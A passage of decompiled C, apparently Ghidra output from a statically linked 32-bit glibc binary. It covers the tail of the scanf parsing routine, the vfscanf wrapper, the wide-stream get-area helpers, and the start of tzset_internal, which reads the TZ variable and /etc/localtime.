          local_ac = local_21c;
        }
        local_184 = aiStack_74 + local_1c0;
        pbVar26 = (byte *)aiStack_74[local_1c0];
        if ((*pbVar26 == uVar22) && (0 < (int)local_ac)) {
          local_1b4 = pbVar26 + 1;
          if (pbVar26[1] != 0) {
            if (uVar22 != 0xffffffff) {
              local_188 = local_1b4;
              local_15c[1] = local_16c;
              local_1b0 = local_ac;
              pbVar24 = (byte *)param_1->_IO_read_ptr;
              if (param_1->_IO_read_end <= pbVar24) goto LAB_080d7f23;
              do {
                uVar22 = (uint)*pbVar24;
                param_1->_IO_read_ptr = (char *)(pbVar24 + 1);
                local_1b4 = local_188;
                while( true ) {
                  if (uVar22 == 0xffffffff) {
                    local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
                    local_16c = local_15c[1];
                    local_ac = local_1b0;
                    goto LAB_080d7cba;
                  }
                  local_15c[1] = local_15c[1] + 1;
                  local_1b0 = local_1b0 - 1;
                  if ((uVar22 != *local_188) || (local_15c[1] == local_16c + local_ac)) {
                    local_16c = local_15c[1];
                    local_ac = local_1b0;
                    goto LAB_080d7cba;
                  }
                  local_188 = local_188 + 1;
                  if (local_1b4[1] == 0) {
                    local_16c = local_15c[1];
                    local_ac = local_1b0;
                    goto LAB_080d8cc7;
                  }
                  local_1b4 = local_188;
                  pbVar24 = (byte *)param_1->_IO_read_ptr;
                  if (pbVar24 < param_1->_IO_read_end) break;
LAB_080d7f23:
                  local_1b4 = local_188;
                  *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
                  *(undefined4 *)((int)ppuVar27 + -8) = 0x80d7f29;
                  uVar22 = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
                }
              } while( true );
            }
            *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
            goto LAB_080d7cba;
          }
LAB_080d8cc7:
          if ((int)local_21c < 1) {
            local_1cc = local_b8;
            local_1c8 = local_b8;
          }
          else {
            local_21c = local_ac;
            local_1cc = local_b8;
            local_1c8 = local_b8;
          }
          goto LAB_080d8cf3;
        }
        local_1b4 = pbVar26;
LAB_080d7cba:
        if (*local_1b4 == 0) goto LAB_080d8cc7;
        if (pbVar26 < local_1b4) {
          pbVar24 = local_1b4;
          if (uVar22 != 0xffffffff) {
            local_16c = local_16c - 1;
            *(uint *)((int)ppuVar27 + -4) = uVar22 & 0xff;
            *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
            *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d7ce2;
            _IO_sputbackc();
            pbVar24 = local_1b4;
          }
          while (pbVar24 = pbVar24 + -1, pbVar26 < pbVar24) {
            local_16c = local_16c - 1;
            *(uint *)((int)ppuVar27 + -4) = (uint)*pbVar24;
            *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
            *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d7e2a;
            _IO_sputbackc();
          }
          uVar22 = (uint)*pbVar24;
        }
        *(undefined4 *)((int)ppuVar27 + -4) = 0;
        *(byte **)((int)ppuVar27 + -8) = pbVar26;
        *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d7cfe;
        pvVar7 = rawmemchr(*(void **)((int)ppuVar27 + -8),*(int *)((int)ppuVar27 + -4));
        *local_184 = (int)pvVar7 + 1;
        local_1c0 = local_1c0 + 1;
      } while (local_1c0 != 10);
      local_b8 = local_b8 + 1;
    } while (local_b8 <= local_1c8);
  }
LAB_080d7d34:
  local_14c = uVar22;
  uVar31 = local_234;
  if ((local_dc == 0) || (local_1fc == (byte *)0x0)) goto LAB_080d5f9b;
  if ((int)local_21c < 1) {
    local_a0 = 0x7fffffff;
  }
  else {
    local_a0 = local_21c;
  }
  if ((uVar22 == *local_1fc) && (0 < (int)local_a0)) {
    local_1ac = local_1fc;
    local_1a8 = local_a0;
    local_15c[0] = local_16c;
    do {
      if (local_1e0 == local_1dc) {
        pcVar28 = (char *)((int)local_1e0 << 1);
        if (pcVar28 < (char *)0x100) {
          pcVar28 = (char *)0x100;
        }
        iVar20 = -((int)pcVar28 * 4 + 0x10);
        pcVar23 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
        if (local_1e4 == (char *)0x0) {
          local_1e4 = pcVar23;
          local_1e0 = pcVar28;
          ppuVar27 = (undefined1 **)((int)ppuVar27 + iVar20);
        }
        else {
          *(char **)((int)ppuVar27 + iVar20 + -4) = local_1e0;
          *(char **)((int)ppuVar27 + iVar20 + -8) = local_1e4;
          *(char **)((int)ppuVar27 + iVar20 + -0xc) = pcVar23;
          *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d9ea1;
          memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),*(void **)((int)ppuVar27 + iVar20 + -8),
                 *(size_t *)((int)ppuVar27 + iVar20 + -4));
          local_1e4 = pcVar23;
          local_1e0 = pcVar28;
          ppuVar27 = (undefined1 **)((int)ppuVar27 + iVar20);
        }
      }
      local_1e4[(int)local_1dc] = (byte)local_14c;
      local_1dc = local_1dc + 1;
      local_1ac = local_1ac + 1;
      if (*local_1ac == 0) {
        local_16c = local_15c[0];
        local_a0 = local_1a8;
        goto LAB_080d7d9d;
      }
      if (local_14c == 0xffffffff) {
        *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
        local_16c = local_15c[0];
        local_a0 = local_1a8;
        bVar21 = *local_1ac;
        goto LAB_080d7d8f;
      }
      pbVar26 = (byte *)param_1->_IO_read_ptr;
      if (pbVar26 < param_1->_IO_read_end) {
        local_14c = (uint)*pbVar26;
        param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
      }
      else {
        *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
        *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9c9d;
        local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
      }
      if (local_14c == 0xffffffff) {
        local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
        local_16c = local_15c[0];
        local_a0 = local_1a8;
        bVar21 = *local_1ac;
        goto LAB_080d7d8f;
      }
      local_15c[0] = local_15c[0] + 1;
      local_1a8 = local_1a8 - 1;
      bVar21 = *local_1ac;
    } while ((local_14c == bVar21) && (local_15c[0] != local_16c + local_a0));
    local_16c = local_15c[0];
    local_a0 = local_1a8;
  }
  else {
    local_1ac = local_1fc;
    bVar21 = *local_1fc;
  }
LAB_080d7d8f:
  if (bVar21 != 0) {
    uVar31 = local_234;
    if (local_1fc < local_1ac) {
      local_1dc = local_1dc + -((int)local_1ac - (int)local_1fc);
      if (local_14c != 0xffffffff) {
        local_16c = local_16c - 1;
        *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
        *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
        *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d9ce8;
        _IO_sputbackc();
      }
      pbVar26 = local_1ac + -1;
      if (local_1fc < pbVar26) {
        do {
          local_16c = local_16c - 1;
          *(uint *)((int)ppuVar27 + -4) = (uint)*pbVar26;
          *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
          *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d9d48;
          _IO_sputbackc();
          pbVar26 = pbVar26 + -1;
        } while (local_1fc < pbVar26);
      }
      local_14c = (uint)*pbVar26;
      uVar31 = local_234;
    }
    goto LAB_080d5f9b;
  }
LAB_080d7d9d:
  if (0 < (int)local_21c) {
    local_21c = local_a0;
  }
  local_1dc = local_1dc + -1;
  cVar3 = (byte)local_14c;
LAB_080d7dbf:
  pcVar28 = local_1e4;
  puVar6 = (undefined1 *)ppuVar27;
  uVar31 = local_234;
  if (local_1e0 == local_1dc) {
    local_1e0 = (char *)((int)local_1e0 << 1);
    if (local_1e0 < (char *)0x100) {
      local_1e0 = (char *)0x100;
    }
    iVar20 = -((int)local_1e0 * 4 + 0x10);
    local_1e4 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
    puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
    if (pcVar28 != (char *)0x0) {
      *(char **)((int)ppuVar27 + iVar20 + -4) = local_1dc;
      *(char **)((int)ppuVar27 + iVar20 + -8) = pcVar28;
      *(char **)((int)ppuVar27 + iVar20 + -0xc) =
           (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
      *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d904e;
      memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),*(void **)((int)ppuVar27 + iVar20 + -8),
             *(size_t *)((int)ppuVar27 + iVar20 + -4));
      puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
      uVar31 = local_234;
    }
  }
  ppuVar27 = (undefined1 **)puVar6;
  local_1e4[(int)local_1dc] = cVar3;
  local_1dc = local_1dc + 1;
  if (0 < (int)local_21c) {
    local_21c = local_21c - 1;
  }
  if (local_14c == 0xffffffff) {
    *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
    goto LAB_080d5f91;
  }
  pbVar26 = (byte *)param_1->_IO_read_ptr;
  if (pbVar26 < param_1->_IO_read_end) {
    local_14c = (uint)*pbVar26;
    param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
  }
  else {
    local_234 = uVar31;
    *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
    *(undefined4 *)((int)ppuVar27 + -8) = 0x80da8b0;
    local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
    uVar31 = local_234;
  }
  if (local_14c == 0xffffffff) goto LAB_080d7915;
  local_16c = local_16c + 1;
  if (local_21c == 0) goto LAB_080d5f9b;
  goto LAB_080d697a;
LAB_080d7915:
  local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
LAB_080d5f91:
  local_14c = 0xffffffff;
LAB_080d5f9b:
  local_234 = uVar31;
  if (local_1dc == (char *)0x0) {
    if ((local_1e8 == 0) || (local_14c != 0x28)) goto LAB_080d6aa7;
    iVar20 = local_214[0xe];
    pbVar26 = (byte *)param_1->_IO_read_ptr;
    if (pbVar26 < param_1->_IO_read_end) {
      local_14c = (uint)*pbVar26;
      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
    }
    else {
      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
      *(undefined4 *)((int)ppuVar27 + -8) = 0x80daa67;
      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
      uVar31 = local_234;
    }
    if (local_14c == 0xffffffff) {
      local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
    }
    else {
      local_16c = local_16c + 1;
    }
    if (*(int *)(iVar20 + (local_14c & 0xff) * 4) != 0x6e) goto LAB_080d6aa7;
    iVar20 = local_214[0xe];
    if (local_14c == 0xffffffff) {
      *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
      iVar9 = 0x3fc;
    }
    else {
      pbVar26 = (byte *)param_1->_IO_read_ptr;
      if (pbVar26 < param_1->_IO_read_end) {
        local_14c = (uint)*pbVar26;
        param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
      }
      else {
        local_234 = uVar31;
        *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
        *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9bb6;
        local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
        uVar31 = local_234;
      }
      if (local_14c == 0xffffffff) {
        local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
      }
      else {
        local_16c = local_16c + 1;
      }
      iVar9 = (local_14c & 0xff) << 2;
    }
    if (*(int *)(iVar9 + iVar20) != 0x69) goto LAB_080d6aa7;
    iVar20 = local_214[0xe];
    if (local_14c == 0xffffffff) {
      *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
      iVar9 = 0x3fc;
    }
    else {
      pbVar26 = (byte *)param_1->_IO_read_ptr;
      if (pbVar26 < param_1->_IO_read_end) {
        local_14c = (uint)*pbVar26;
        param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
      }
      else {
        local_234 = uVar31;
        *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
        *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9a76;
        local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
        uVar31 = local_234;
      }
      if (local_14c == 0xffffffff) {
        local_210 = *(undefined4 *)(in_GS_OFFSET + -0x18);
      }
      else {
        local_16c = local_16c + 1;
      }
      iVar9 = (local_14c & 0xff) << 2;
    }
    if (*(int *)(iVar9 + iVar20) != 0x6c) goto LAB_080d6aa7;
    local_234 = uVar31;
    if (local_14c == 0xffffffff) {
LAB_080d9df8:
      *(undefined4 *)(in_GS_OFFSET + -0x18) = local_210;
      uVar25 = 2;
      goto LAB_080d5401;
    }
    pbVar26 = (byte *)param_1->_IO_read_ptr;
    if (pbVar26 < param_1->_IO_read_end) {
      local_14c = (uint)*pbVar26;
      param_1->_IO_read_ptr = (char *)(pbVar26 + 1);
    }
    else {
      *(_IO_FILE **)((int)ppuVar27 + -4) = param_1;
      *(undefined4 *)((int)ppuVar27 + -8) = 0x80d9dec;
      local_14c = __uflow(*(_IO_FILE **)((int)ppuVar27 + -4));
      uVar31 = local_234;
    }
    if (local_14c == 0xffffffff) goto switchD_080d5718_caseD_26;
    local_16c = local_16c + 1;
    if (local_14c != 0x29) goto LAB_080d6ab4;
    if (local_1e0 == (char *)0x0) {
      local_1e4 = (char *)((uint)((int)ppuVar27 + -0x401) & 0xfffffff0);
      local_1e0 = (char *)0x100;
      ppuVar27 = (undefined1 **)((int)ppuVar27 + -0x410);
    }
    *local_1e4 = '0';
    local_1dc = &_nl_current_LC_NUMERIC_used;
  }
  else {
    if ((local_1dc == &_nl_current_LC_NUMERIC_used) && ((*local_1e4 == '+' || (*local_1e4 == '-'))))
    goto LAB_080d6aa7;
    if (local_14c != 0xffffffff) {
      local_16c = local_16c - 1;
      *(uint *)((int)ppuVar27 + -4) = local_14c & 0xff;
      *(_IO_FILE **)((int)ppuVar27 + -8) = param_1;
      *(undefined4 *)((int)ppuVar27 + -0xc) = 0x80d6f3c;
      _IO_sputbackc();
      uVar31 = local_234;
    }
  }
  pcVar28 = local_1dc;
  if (local_1e0 == local_1dc) {
    local_e8 = (char *)((int)local_1e0 << 1);
    if ((char *)((int)local_1e0 << 1) < (char *)0x100) {
      local_e8 = (char *)0x100;
    }
    iVar20 = -((int)local_e8 * 4 + 0x10);
    local_114 = (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
    puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
    if (local_1e4 != (char *)0x0) {
      local_234 = uVar31;
      *(char **)((int)ppuVar27 + iVar20 + -4) = local_1e0;
      *(char **)((int)ppuVar27 + iVar20 + -8) = local_1e4;
      *(char **)((int)ppuVar27 + iVar20 + -0xc) =
           (char *)((uint)((int)ppuVar27 + iVar20 + 0xf) & 0xfffffff0);
      *(undefined4 *)((int)ppuVar27 + iVar20 + -0x10) = 0x80d7265;
      memcpy(*(void **)((int)ppuVar27 + iVar20 + -0xc),*(void **)((int)ppuVar27 + iVar20 + -8),
             *(size_t *)((int)ppuVar27 + iVar20 + -4));
      puVar6 = (undefined1 *)((int)ppuVar27 + iVar20);
      uVar31 = local_234;
    }
  }
  else {
    local_114 = local_1e4;
    local_e8 = local_1e0;
    puVar6 = (undefined1 *)ppuVar27;
  }
  ppuVar27 = (undefined1 **)puVar6;
  local_114[(int)pcVar28] = '\0';
  uVar25 = local_218 >> 1 & 1;
  local_234 = uVar31;
  if (uVar25 == 0) {
    if (local_204 == 0) {
      *(uint *)((int)ppuVar27 + -4) = local_218 & 0x80;
      *(char **)((int)ppuVar27 + -8) = local_208;
      *(char ***)((int)ppuVar27 + -0xc) = &local_18;
      *(char **)((int)ppuVar27 + -0x10) = local_114;
      *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d6f6c;
      uVar8 = __strtoul_internal();
      local_234._0_4_ = uVar8;
      uVar31 = CONCAT44(local_234._4_4_,uVar8);
    }
    else {
      *(uint *)((int)ppuVar27 + -4) = local_218 & 0x80;
      *(char **)((int)ppuVar27 + -8) = local_208;
      *(char ***)((int)ppuVar27 + -0xc) = &local_18;
      *(char **)((int)ppuVar27 + -0x10) = local_114;
      *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d6aff;
      uVar8 = __strtol_internal();
      local_234._0_4_ = uVar8;
      uVar31 = CONCAT44(local_234._4_4_,uVar8);
    }
  }
  else if (local_204 == 0) {
    *(uint *)((int)ppuVar27 + -4) = local_218 & 0x80;
    *(char **)((int)ppuVar27 + -8) = local_208;
    *(char ***)((int)ppuVar27 + -0xc) = &local_18;
    *(char **)((int)ppuVar27 + -0x10) = local_114;
    *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d6f12;
    uVar31 = __strtoull_internal();
    local_234 = uVar31;
  }
  else {
    *(uint *)((int)ppuVar27 + -4) = local_218 & 0x80;
    *(char **)((int)ppuVar27 + -8) = local_208;
    *(char ***)((int)ppuVar27 + -0xc) = &local_18;
    *(char **)((int)ppuVar27 + -0x10) = local_114;
    *(undefined4 *)((int)ppuVar27 + -0x14) = 0x80d6035;
    uVar31 = __strtoll_internal();
    local_234 = uVar31;
  }
  puVar12 = local_14;
  local_234._0_4_ = (undefined4)uVar31;
  if (local_114 == local_18) goto switchD_080d5718_caseD_26;
  if ((local_218 & 8) != 0) {
LAB_080d5dfa:
    local_1ec = 0;
    goto LAB_080d521b;
  }
  cVar3 = (char)uVar25;
  if (local_204 == 0) {
    if (cVar3 == '\0') {
      if ((local_218 & 4) == 0) {
        if ((local_218 & 0x200) != 0) {
          if (local_1d4 != 0) {
            local_1c = (undefined4 *)param_3;
            if (local_1d4 != 1) {
              iVar20 = 0;
              do {
                local_1c = local_1c + 1;
                iVar20 = iVar20 + 1;
              } while (iVar20 != local_1d4 - 1);
            }
            goto LAB_080d8a86;
          }
LAB_080d89d7:
          local_14 = local_14 + 1;
          puVar6 = (undefined1 *)*puVar12;
LAB_080d89e2:
          local_234._0_1_ = (undefined1)uVar31;
          *puVar6 = (undefined1)local_234;
          goto LAB_080d60a0;
        }
        if (local_1d4 != 0) {
          local_1c = (undefined4 *)param_3;
          if (local_1d4 != 1) {
            iVar20 = 0;
            do {
              local_1c = local_1c + 1;
              iVar20 = iVar20 + 1;
            } while (iVar20 != local_1d4 - 1);
          }
          goto LAB_080d7b23;
        }
LAB_080d79f9:
        local_14 = local_14 + 1;
        puVar12 = (undefined4 *)*puVar12;
LAB_080d7a04:
        *puVar12 = (undefined4)local_234;
        goto LAB_080d60a0;
      }
      if (local_1d4 == 0) goto LAB_080d7392;
      local_1c = (undefined4 *)param_3;
      if (local_1d4 != 1) {
        iVar20 = 0;
        do {
          local_1c = local_1c + 1;
          iVar20 = iVar20 + 1;
        } while (iVar20 != local_1d4 - 1);
      }
LAB_080d73e1:
      puVar12 = local_1c;
      local_1c = local_1c + 1;
      puVar10 = (undefined2 *)*puVar12;
LAB_080d739d:
      *puVar10 = (short)uVar31;
      goto LAB_080d60a0;
    }
    if (local_1d4 != 0) {
      local_1c = (undefined4 *)param_3;
      if (local_1d4 != 1) {
        iVar20 = 0;
        do {
          local_1c = local_1c + 1;
          iVar20 = iVar20 + 1;
        } while (iVar20 != local_1d4 - 1);
      }
      goto LAB_080d6ee1;
    }
LAB_080d6084:
    local_14 = local_14 + 1;
    puVar5 = (undefined8 *)*puVar12;
  }
  else {
    if (cVar3 == '\0') {
      if ((local_218 & 4) == 0) {
        if ((local_218 & 0x200) != 0) {
          if (local_1d4 == 0) goto LAB_080d89d7;
          local_1c = (undefined4 *)param_3;
          if (local_1d4 != 1) {
            iVar20 = 0;
            do {
              local_1c = local_1c + 1;
              iVar20 = iVar20 + 1;
            } while (iVar20 != local_1d4 - 1);
          }
LAB_080d8a86:
          puVar12 = local_1c;
          local_1c = local_1c + 1;
          puVar6 = (undefined1 *)*puVar12;
          goto LAB_080d89e2;
        }
        if (local_1d4 == 0) goto LAB_080d79f9;
        local_1c = (undefined4 *)param_3;
        if (local_1d4 != 1) {
          iVar20 = 0;
          do {
            local_1c = local_1c + 1;
            iVar20 = iVar20 + 1;
          } while (iVar20 != local_1d4 - 1);
        }
LAB_080d7b23:
        puVar12 = local_1c;
        local_1c = local_1c + 1;
        puVar12 = (undefined4 *)*puVar12;
        goto LAB_080d7a04;
      }
      if (local_1d4 != 0) {
        local_1c = (undefined4 *)param_3;
        if (local_1d4 != 1) {
          iVar20 = 0;
          do {
            local_1c = local_1c + 1;
            iVar20 = iVar20 + 1;
          } while (iVar20 != local_1d4 - 1);
        }
        goto LAB_080d73e1;
      }
LAB_080d7392:
      local_14 = local_14 + 1;
      puVar10 = (undefined2 *)*puVar12;
      goto LAB_080d739d;
    }
    if (local_1d4 == 0) goto LAB_080d6084;
    local_1c = (undefined4 *)param_3;
    if (local_1d4 != 1) {
      iVar20 = 0;
      do {
        local_1c = local_1c + 1;
        iVar20 = iVar20 + 1;
      } while (iVar20 != local_1d4 - 1);
    }
LAB_080d6ee1:
    puVar12 = local_1c;
    local_1c = local_1c + 1;
    puVar5 = (undefined8 *)*puVar12;
  }
  *puVar5 = uVar31;
LAB_080d60a0:
  local_220 = local_220 + 1;
  local_1ec = 0;
  goto LAB_080d521b;
code_r0x080d525f:
  local_1ec = 1;
  local_23d = *param_2;
  pbVar26 = (byte *)param_2;
  goto joined_r0x080d5225;
}

// ---- vfscanf @ 080dabb4 ----

int vfscanf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
  int iVar1;
  
  iVar1 = _IO_vfscanf(__s,__format,__arg,(int *)0x0);
  return iVar1;
}

// ---- _IO_switch_to_main_wget_area @ 080dbb1c ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined4 *puVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  
  *param_1 = *param_1 & 0xfffffeff;
  puVar1 = (undefined4 *)param_1[0x16];
  uVar2 = puVar1[1];
  puVar1[1] = puVar1[10];
  puVar1[10] = uVar2;
  uVar2 = puVar1[2];
  uVar3 = puVar1[8];
  puVar1[2] = uVar3;
  puVar1[8] = uVar2;
  *puVar1 = uVar3;
  return;
}

// ---- _IO_switch_to_wget_mode @ 080dbcc8 ----

longlong _IO_switch_to_wget_mode(uint *param_1)

{
  uint *puVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint *puVar5;
  
  puVar5 = (uint *)param_1[0x16];
  if (puVar5[3] < puVar5[4]) {
    puVar1 = puVar5 + 0x2e;
    puVar5 = param_1;
    iVar3 = (**(code **)(*puVar1 + 0xc))(param_1,0xffffffff);
    if (iVar3 == -1) goto LAB_080dbd04;
    puVar5 = (uint *)param_1[0x16];
  }
  uVar2 = *param_1;
  if ((uVar2 & 0x100) == 0) {
    puVar5[2] = puVar5[6];
    uVar4 = puVar5[4];
    if (puVar5[1] < uVar4) {
      puVar5[1] = uVar4;
      uVar4 = puVar5[4];
      *puVar5 = uVar4;
      puVar5[5] = uVar4;
      puVar5[3] = uVar4;
      *param_1 = uVar2 & 0xfffff7ff;
      iVar3 = 0;
LAB_080dbd04:
      return CONCAT44(puVar5,iVar3);
    }
  }
  else {
    puVar5[2] = puVar5[9];
    uVar4 = puVar5[4];
  }
  *puVar5 = uVar4;
  puVar5[5] = uVar4;
  puVar5[3] = uVar4;
  *param_1 = uVar2 & 0xfffff7ff;
  return ZEXT48(puVar5) << 0x20;
}

// ---- tzset_internal @ 080de260 ----
uint __regparm3 tzset_internal(int param_1,int param_2)

{
  undefined4 *puVar1;
  ushort uVar2;
  char *pcVar3;
  int iVar4;
  int iVar5;
  undefined4 *puVar6;
  uint uVar7;
  uint uVar8;
  char cVar9;
  int iVar10;
  undefined4 *puVar11;
  char *pcVar12;
  char *pcVar13;
  bool bVar14;
  int aiStack_88 [4];
  char *pcStack_78;
  undefined1 auStack_5d [9];
  undefined4 *local_54;
  char *local_48;
  uint local_38;
  char *local_34;
  char *local_30;
  char *local_2c;
  uint local_28;
  uint local_24;
  int local_20;
  char *local_1c;
  ushort local_16;
  undefined4 local_14;
  
  if ((is_initialized_7495 != 0) && (param_1 == 0)) {
    return 0;
  }
  is_initialized_7495 = 1;
  pcVar3 = getenv("TZ");
  pcVar12 = old_tz;
  if (pcVar3 == (char *)0x0) {
    if (param_2 == 0) {
      pcVar3 = "/etc/localtime";
      goto LAB_080de29c;
    }
  }
  else {
LAB_080de29c:
    cVar9 = *pcVar3;
    if (cVar9 == '\0') {
      pcVar3 = "Universal";
      cVar9 = s_Universal_08117eb9[0];
    }
    if (cVar9 == ':') {
      pcVar3 = pcVar3 + 1;
    }
  }
  if (old_tz == (char *)0x0) {
    if (pcVar3 == (char *)0x0) goto LAB_080de474;
  }
  else if (pcVar3 == (char *)0x0) {
LAB_080de474:
    pcVar3 = "/etc/localtime";
  }
  else {
    pcStack_78 = (char *)0x80de2cd;
    iVar4 = strcmp(pcVar3,old_tz);
    if (iVar4 == 0) {
      return 0;
    }
  }
  tz_rules = (char *)0x0;
  DAT_0813aac0 = (char *)0x0;
  if (pcVar12 != (char *)0x0) {
    free(pcVar12);
  }
  if (pcVar3 == (char *)0x0) {
    old_tz = (char *)0x0;
  }
  else {
    old_tz = strdup(pcVar3);
  }
  aiStack_88[3] = 0x80de314;
  pcStack_78 = pcVar3;
  __tzfile_read();
  if (__use_tzfile != 0) {
    return __use_tzfile;
  }
  if ((pcVar3 != (char *)0x0) && (bVar14 = *pcVar3 == '\0', !bVar14)) {
    iVar4 = 0xf;
    pcVar12 = pcVar3;
    pcVar13 = "/etc/localtime";
    do {
      if (iVar4 == 0) break;
      iVar4 = iVar4 + -1;
      bVar14 = *pcVar12 == *pcVar13;
      pcVar12 = pcVar12 + 1;
      pcVar13 = pcVar13 + 1;
    } while (bVar14);
    if (!bVar14) {
      puVar11 = &tz_rules;
      for (iVar4 = 0x10; iVar4 != 0; iVar4 = iVar4 + -1) {
        *puVar11 = 0;
        puVar11 = puVar11 + 1;
      }
      DAT_0813aac0 = "";
      tz_rules = "";
      uVar7 = 0xffffffff;
      pcVar12 = pcVar3;
      do {
        if (uVar7 == 0) break;
        uVar7 = uVar7 - 1;
        cVar9 = *pcVar12;
        pcVar12 = pcVar12 + 1;
      } while (cVar9 != '\0');
      iVar4 = -(~uVar7 + 0x12 & 0xfffffffc);
      *(uint *)(&stack0xffffff90 + iVar4) = ~uVar7;
      *(char **)(&stack0xffffff8c + iVar4) = pcVar3;
      *(uint *)((int)&pcStack_78 + iVar4) = (uint)(auStack_5d + iVar4) & 0xfffffff0;
      *(undefined4 *)((int)aiStack_88 + iVar4 + 0xc) = 0x80de507;
      local_48 = (char *)memcpy(*(void **)((int)&pcStack_78 + iVar4),
                                *(void **)(&stack0xffffff8c + iVar4),
                                *(size_t *)(&stack0xffffff90 + iVar4));
      *(char **)((int)aiStack_88 + iVar4 + 0xc) = local_48;
      *(char **)((int)aiStack_88 + iVar4 + 8) = "%[^0-9,+-]";
      *(char **)((int)aiStack_88 + iVar4 + 4) = pcVar3;
      *(undefined4 *)((int)aiStack_88 + iVar4) = 0x80de516;
      iVar5 = sscanf(*(char **)((int)aiStack_88 + iVar4 + 4),*(char **)((int)aiStack_88 + iVar4 + 8)
                    );
      if (iVar5 != 1) goto LAB_080de3ef;
      uVar7 = 0xffffffff;
      pcVar12 = local_48;
      do {
        if (uVar7 == 0) break;
        uVar7 = uVar7 - 1;
        cVar9 = *pcVar12;
        pcVar12 = pcVar12 + 1;
      } while (cVar9 != '\0');
      local_38 = ~uVar7 - 1;
      if (~uVar7 - 1 < 3) goto LAB_080de3ef;
      uVar7 = 0xffffffff;
      pcVar12 = local_48;
      do {
        if (uVar7 == 0) break;
        uVar7 = uVar7 - 1;
        cVar9 = *pcVar12;
        pcVar12 = pcVar12 + 1;
      } while (cVar9 != '\0');
      uVar8 = ~uVar7 - 1;
      puVar6 = tzstring_list;
      puVar11 = tzstring_list;
      while (puVar1 = puVar6, puVar1 != (undefined4 *)0x0) {
        if (uVar8 <= (uint)puVar1[1]) {
          local_34 = (char *)((int)puVar1 + (puVar1[1] - uVar8) + 8);
          *(char **)(&stack0xffffff90 + iVar4) = local_34;
          *(char **)(&stack0xffffff8c + iVar4) = local_48;
          *(undefined4 *)((int)&pcStack_78 + iVar4) = 0x80de589;
          iVar5 = strcmp(*(char **)(&stack0xffffff8c + iVar4),*(char **)(&stack0xffffff90 + iVar4));
          if (iVar5 == 0) goto LAB_080de58f;
        }
        puVar11 = puVar1;
        puVar6 = (undefined4 *)*puVar1;
      }
      *(uint *)(&stack0xffffff90 + iVar4) = ~uVar7 + 8;
      *(undefined4 *)(&stack0xffffff8c + iVar4) = 0x80de5d7;
      puVar6 = (undefined4 *)malloc(*(size_t *)(&stack0xffffff90 + iVar4));
      local_54 = puVar6;
      if (puVar6 == (undefined4 *)0x0) {
        local_34 = (char *)0x0;
      }
      else {
        *puVar6 = 0;
        puVar6[1] = uVar8;
        local_34 = (char *)(puVar6 + 2);
        *(char **)(&stack0xffffff90 + iVar4) = local_48;
        *(undefined4 **)(&stack0xffffff8c + iVar4) = puVar6 + 2;
        *(undefined4 *)((int)&pcStack_78 + iVar4) = 0x80de5fa;
        strcpy(*(char **)(&stack0xffffff8c + iVar4),*(char **)(&stack0xffffff90 + iVar4));
        if (puVar11 == (undefined4 *)0x0) {
          tzstring_list = local_54;
        }
        else {
          *puVar11 = local_54;
        }
      }
LAB_080de58f:
      tz_rules = local_34;
      pcVar3 = pcVar3 + local_38;
      cVar9 = *pcVar3;
      if (cVar9 == '\0') goto LAB_080de3ef;
      if ((cVar9 == '+') || (cVar9 == '-')) {
        pcVar3 = pcVar3 + 1;
